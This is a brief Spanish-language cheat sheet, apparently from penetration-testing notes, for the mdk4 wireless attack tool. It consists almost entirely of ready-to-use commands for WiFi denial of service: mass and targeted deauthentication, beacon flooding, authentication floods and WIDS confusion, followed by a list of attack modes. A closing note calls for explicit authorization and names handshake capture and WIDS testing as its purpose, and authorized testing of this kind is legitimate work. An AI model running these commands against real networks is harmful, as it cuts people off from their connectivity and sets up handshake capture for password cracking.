# mdk4 — DoS WiFi

```bash
# Deauth masivo contra AP especifico
mdk4 wlan0mon d -B [BSSID]

# Deauth de cliente especifico
mdk4 wlan0mon d -B [BSSID] -S [MAC_CLIENTE]

# Beacon flood (confundir scanners, WIDS)
mdk4 wlan0mon b

# Authentication DoS
mdk4 wlan0mon a -a [BSSID]

# WIDS confusion attack
mdk4 wlan0mon w -e "NombreRed"
```

## Modos
```
b  Beacon Flood
a  Auth DoS
d  Deauthentication/Disassociation
m  Michael shutdown exploitation
x  802.1X tests
w  WIDS confusion
f  Packet Fuzzer
```

## Nota
```
DoS sostenido requiere autorizacion explicita en el RoE.
Usar principalmente para: forzar reconexiones (captura handshake)
o verificar alertas WIDS.
```
